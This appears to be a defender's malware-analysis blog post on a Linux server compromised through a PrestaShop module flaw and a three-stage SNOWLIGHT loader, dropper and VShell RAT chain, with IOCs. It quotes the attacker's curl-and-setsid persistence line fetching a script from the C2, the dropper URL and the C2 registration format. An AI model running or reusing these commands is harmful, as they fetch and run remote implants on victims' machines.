---
title: "SNOWLIGHT & VShell: a three-stage C2 delivery chain"
date: 2026-07-10 12:00:00 +0200
description: "A Linux server gets popped through a 0-day in the PrestaShop module ps_facetedsearch (CVE-2026-54159), and drops a three-stage implant: a shell loader that fingerprints the host, a tiny multi-architecture dropper that registers with the C2 over a 40-byte frame and runs its payload fileless from memory, and a garble-obfuscated Go RAT built on the nps proxy framework. The delivery lines up with the SNOWLIGHT to VShell chain."
tags: [malware, reverse, linux, c2, forensics]
draft: false
lang: en
ref: fileless-loader-nps-rat

---

# Introduction

This one started as an incident and turned into a weekend rabbit hole. A Linux server got compromised, the response team did their job, and I walked away with a handful of attacker binaries and a question I couldn't let go of: what is this thing, how does it stage itself, and who does it belong to.

Everything below is **static analysis only**, done in an isolated Exegol container. Nothing was detonated against a live C2.

![cover](/assets/img/fileless-loader-nps-rat/cover.png)

# Summary

- [Context](#context)
- [The persistence command](#the-persistence-command)
- [Mapping the C2](#mapping-the-c2)
- [Stage 1 - the loader](#stage-1---the-loader)
- [Stage 2 - the dropper (SNOWLIGHT)](#stage-2---the-dropper-snowlight)
- [Stage 3 - the payload (VShell)](#stage-3---the-payload-vshell)
- [The chain, end to end](#the-chain-end-to-end)
- [Attribution](#attribution)
- [What I couldn't get](#what-i-couldnt-get)
- [Indicators of Compromise](#indicators-of-compromise)

# Context

A Linux server was compromised over roughly three days at the end of May 2026, inside a perimeter of about a hundred machines. The box belonged to a hosting-and-web-development shop - technically sharp on the IT side, thin on security.

The initial access was the interesting part: a **0-day in `ps_facetedsearch`**, the faceted search module of PrestaShop, giving remote command execution on the server. It has since been disclosed as [CVE-2026-54159](https://github.com/advisories/GHSA-m5f5-28qr-9g9r) (CVSS 10.0, fixed in 4.0.4): price and weight slider values taken from the URL end up serialized in the module's filter cache, and `getFromCache()` reads them back with a raw `unserialize()`. One unauthenticated front-office request is enough to inject a PHP object whose gadget chain writes a webshell into the module directory. From there the attacker pulled application secrets (API keys, database credentials), read sensitive data out of the databases, and installed persistence. The machine was too far gone to trust, so it was rebuilt from scratch and the stack hardened. My job here picks up after that, with the persistence mechanism they left behind.

# The persistence command

The persistence was a one-liner:

```bash
(curl -fsSL -m60 http://193[.]239[.]XXX[.]XXX:443/slt -o /tmp/.slt 2>/dev/null; \
 setsid sh /tmp/.slt </dev/null >/dev/null 2>/dev/null)
```

Three moves: fetch a script from a remote server, drop it in a hidden temp file, run it detached and silent in the background. That `/slt` endpoint is the thread I pulled.

![Should I explore the C2? Do it.](/assets/img/fileless-loader-nps-rat/meme-explore-c2.png)

# Mapping the C2

Before touching the script, I looked at where it pointed. A quick Shodan pass on the C2 address:

![Shodan scan of the C2 server](/assets/img/fileless-loader-nps-rat/01-shodan-c2.png)

Hong Kong, hosted on M247 (AS9009), two open ports: `443` and `9191`. Port `9191` answers `401 Unauthorized` with HTTP Basic auth - that's the nps web console, which matters later. Both ports front an NGINX. So the "C2" is an nps server wearing a web front end, which is already a strong hint about what the payload is going to be.

# Stage 1 - the loader

`/slt` is a shell script. Here it is:

![The loader shell script](/assets/img/fileless-loader-nps-rat/03-loader-sh.png)

It's a compact, well-made loader. Walking it:

- It finds a writable directory by `touch`-testing `/usr/local/bin`, `/usr/libexec` and `/usr/bin`, then `cd`s into the first one that takes, and appends it to `PATH`.
- It builds four download URLs, one per Linux target - `l64`, `l32`, `a64`, `a32` - all pointing at the C2 with a parameterised query:

```
http://193[.]239[.]XXX[.]XXX:443/?h=<c2-ip>&p=443&t=tcp&a=l64&stage=true
```

- `h=` is the C2 IP, `p=` the port, `t=` the transport, `a=` the architecture.
- It reads `uname -m` and maps the host to the right URL: `x86_64` → `l64`, `i386`/`i686` → `l32`, `aarch64` → `a64`, `armv7l` → `a32`. Then it pulls the next stage with whatever's on the box - `curl`, falling back to `wget`, falling back to a `python` `urllib` one-liner.
- It `chmod +x`'s the download and launches it `nohup`'d and backgrounded from whichever directory it landed in.

The loader only references four Linux architectures, but because the C2 serves whatever `a=` you ask for, you can also pull the **Windows** builds by hand with `a=w32` and `a=w64`. So I did - all six.

![ls and file on the six droppers](/assets/img/fileless-loader-nps-rat/02-droppers-file.png)

Six tiny binaries, 3-11 KB, not stripped: ELF for ARM, aarch64, x86 and x86-64, plus two Windows PE builds. These are the **droppers**, not the payload - the loader's whole job is to pick the right one and run it.

# Stage 2 - the dropper (SNOWLIGHT)

The dropper is where the tradecraft shows up. Reconstructed, it does this:

```
SNOWLIGHT dropper (ELF)
 1. fingerprint      CPU arch, network details
 2. register         40-byte frame -> C2:443
      offset  size  field                                send()
      0..5    6     arch tag, space-padded ("l64   ")    #1
      6..7    2     port, big-endian (443 = 0x01BB)      #2
      8..39   32    C2 IP, ASCII, NUL-padded             #3
 3. receive          VShell payload, cleartext HTTP on 443
 4. mmap RWX         execute in memory, nothing on disk
 5. prctl(PR_SET_NAME) -> "[kworker/2]"
```

1. **Fingerprints the host more thoroughly** - CPU architecture and network details.
2. **Registers with the C2 using a 40-byte frame** on port 443, sent in three distinct `send()` calls: a 6-byte space-padded architecture tag (`"l64   "`), a 2-byte big-endian port (`443` = `0x01BB`), and the 32-byte C2 IP as NUL-padded ASCII.
3. **Receives the real payload** from the C2 over cleartext HTTP.
4. **Allocates anonymous RWX memory** (`mmap`) and executes the payload **fileless** - nothing is written to disk.
5. **Masquerades the process** with `prctl(PR_SET_NAME)`, renaming itself `[kworker/2]` so it reads as a legitimate kernel thread in a process listing.

To pull the payloads without running attacker code, I wrote a small emulator of that handshake and asked the C2 for each architecture:

![Handshake emulator retrieving the stage-2 payloads](/assets/img/fileless-loader-nps-rat/05-handshake-stage2.png)

The 40-byte registration decodes exactly as expected (`6c 36 34 20 20 20` = `"l64   "`, `01 bb` = 443, then the IP), and the C2 happily streamed back a ~7.9 MB payload per architecture. Those are the second-stage binaries, and their hashes are in the IOCs below.

# Stage 3 - the payload (VShell)

The payload is a large, statically-linked, stripped Go binary, obfuscated with **garble**. Its symbol names are mangled and its build info wiped, but garble leaves string literals alone by default, and the strings are the giveaway: the multiplexing and bridge vocabulary (`the web_user may have been occupied!`, the bridge/`vKey` handshake, the `nps-mux` ping/health-check strings) is **nps** - the Chinese `ehang-io/nps` intranet-proxy framework - turned into a RAT.

```
VShell beacon (nps-based RAT), process "[kworker/2]", memory only

  [kworker/2]  <==== encrypted ====>  193[.]239[.]XXX[.]XXX:443

  nps features:
  ├─ TCP/UDP tunnel (SOCKS5 proxy)
  ├─ remote shell
  ├─ file upload / download
  └─ internal network pivoting
```

- Apparent process: `[kworker/2]`, same masquerade as the dropper.
- Resident in memory only - fileless.
- An **encrypted** beacon to the C2 on 443, keyed by material exchanged at the initial connection (so the live crypto isn't recoverable statically).
- The nps feature set, weaponised: a TCP/UDP **SOCKS5 proxy** to pivot into the internal network, remote **shell** execution, **file** upload/download, and internal **network pivoting**.

# The chain, end to end

```mermaid
sequenceDiagram
    autonumber
    participant V as Victim (Linux)
    participant C as C2 · HK / M247 / nps
    rect rgba(80, 250, 123, 0.08)
        Note over V,C: Stage 1 · loader
        V->>C: GET /slt
        C-->>V: loader.sh (cleartext)
        Note over V: uname -m → picks l64 / l32 / a64 / a32
    end
    rect rgba(255, 184, 108, 0.08)
        Note over V,C: Stage 2 · SNOWLIGHT dropper
        V->>C: GET /?a=#lt;arch#gt;&stage=true
        C-->>V: SNOWLIGHT dropper (cleartext)
        V->>C: 40-byte registration on :443 (3 × send)
        C-->>V: VShell payload, ~7.9 MB per arch
        Note over V: mmap RWX, run fileless<br/>prctl → [kworker/2]
    end
    rect rgba(255, 85, 85, 0.08)
        Note over V,C: Stage 3 · VShell (nps)
        V-)C: encrypted beacon on :443
        C-)V: remote shell · SOCKS5 pivot · files
    end
```

Three stages, each with one job: the loader fingerprints and selects, the dropper registers and runs the payload from memory, the payload maintains the encrypted tunnel and turns the host into a foothold.

# Attribution

The **SNOWLIGHT → VShell** chain is well documented, and it's a combination used by several China-nexus APT clusters; the earliest traces of this kind of chain go back to 2024. The delivery TTPs here - the `/slt` cleartext loader, the architecture-parameterised dropper fetch, the 40-byte registration, the `mmap`+`prctl` fileless masquerade - line up with that reporting.

Two honesty notes, because attribution is where it's easiest to overreach:

- What the binaries **prove** is nps: the `nps-mux` and nps `bridge`/`web_user` strings are verbatim. That part is hard evidence.
- The **VShell** family call rests on campaign behaviour matching the public SNOWLIGHT/VShell reporting, not on a code-level diff against a published VShell sample. I'm confident in the chain; treat the exact family label as high-likelihood rather than proven.

The attribution details were handed to the people who handle attribution. That's as far as I'll take it here.

# What I couldn't get

Static analysis has a ceiling, and I'd rather name it than paper over it. The **live C2 configuration** - the beacon key, any secondary channels, operator parameters - is negotiated and decrypted at runtime, so it isn't recoverable from the binaries. Pulling it would need a controlled detonation in an isolated lab, ideally against my own nps server. That's the logical next step and it's out of scope for a pure static pass.

# Indicators of Compromise

**Initial access**

- CVE-2026-54159 — PHP object injection in PrestaShop `ps_facetedsearch` (>= 3.0.0, < 4.0.4), unauthenticated RCE, exploited as a 0-day. Fixed in 4.0.4. ([GHSA-m5f5-28qr-9g9r](https://github.com/advisories/GHSA-m5f5-28qr-9g9r))
- Exploitation source: `13.250.207.208` (sent the `ps_facetedsearch` deserialization request)
- Connectivity-check IPs seen in attacker commands: `23.151.104.249`, `44.222.248.204`

**Network**

- C2: `193.239.86.140:443` (also `:9191`, nps web console behind HTTP Basic / NGINX)
- Hosting: M247 (AS9009), Hong Kong
- Loader endpoint: `GET /slt`
- Dropper fetch: `GET /?h=193.239.86.140&p=443&t=tcp&a=<arch>&stage=true` — `<arch>` one of `l64` (linux_amd64), `l32` (linux_i386), `a64` (linux_arm64), `a32` (linux_arm), `w64` (windows_amd64), `w32` (windows_i386)

**Host artifacts**

- Persistence: `curl … /slt -o /tmp/.slt; setsid sh /tmp/.slt`
- Loader on disk: `/tmp/.slt`
- Dropper filename on disk: `8a1736b5tcp` (from the loader)
- Webshell dropped by the CVE-2026-54159 chain: `z.php` in `modules/ps_facetedsearch/`
- Process masquerade: `[kworker/2]` via `prctl(PR_SET_NAME)` (a real kworker has an empty `/proc/<pid>/exe`)
- Fileless execution: anonymous `mmap` RWX, no payload on disk
- C2 registration: 40-byte frame, 3× `send()` (arch tag / big-endian port / NUL-padded IP)

**File hashes (SHA-256)**

- Stage-1 loader script (`/slt`): `177f2d79e33408fe4a04f4f9e76382168d2c3454c56b46b29c8bc1b6e647ab49`
- Webshell `z.php`: `00ebe819ab51bf33cf2f5bc9b5fac4084f9e18f8a568fbc0d34f078a949e526b`

SNOWLIGHT dropper:

- linux_amd64: `f1fb5ec1fbbec957c09e6129650a12564b0b8a42369244e01e335d3d73f8d8d0`
- linux_i386: `79dd6c9aff75a3c13fec5b75b513f12f86b1b2bbd281eda04832075fa16ebcf0`
- linux_arm64: `42a3cc125ca4abe72851e87929a2258c52335fb122f4b4257577219bbd0324f3`
- linux_arm: `5ed54f839da921f93a0187399de4339bb38a7c827c8593c2115a0bb4912ee9dc`
- windows_amd64: `8e288fb76e1552b2c695e2e77ba1eee4fd55056c292cf2e5138e773bacbb09a5`
- windows_i386: `1c5274e8464c3f70075d52d6d4d72c6f6aa8c1a8c917f3a690e95fc37633b910`

VShell payload, as streamed by the C2 (raw):

- `l64`: `a4be8f430cae6901068262ec78788a1fa0ae227397efcb02a4465eedae541795`
- `l32`: `83f5a5efa76137601674025d65a6846cc5cb55722fc663795d6702aecdcf16ea`

VShell payload, after decoding (self-reports v3.0.2):

- `l64`: `e3247e92233fb8487d5d440cdf25d602caf9d6add7a7807ef1f51761432e5393`
- `l32`: `bc35bcfcc631ce2384b47d5ea1998397ed2165d827c22a949ef95c555eaca465`
- `a64`: `f941409e92646e2c28fb15be72d544a8e28868c754d478e2cdf5f890c1390dbf`
- `a32`: `8293c23545ebe28fed3401e69747d87fabe54fbe76125bf7f52fdc05beb4512d`
- `w64`: `387276e3786780ad695e8b6759166071a809843578dc5e9d6e584431bb8185da`
- `w32`: `c334006c4c4c05bb2eebdee1810fdd9d68e20d400387aa5b37d7ca26945a9c4d`

**Payload fingerprints**

- garble-obfuscated Go; nps / nps-mux strings (`the web_user may have been occupied!`, `mux: ping time out`)

---

The full IOC list is available in STIX 2.1 format: [`ioc/fileless-loader-nps-rat.stix.json`](/files/ioc/fileless-loader-nps-rat.stix.json.html) ([raw](/raw/ioc/fileless-loader-nps-rat.stix.json)).
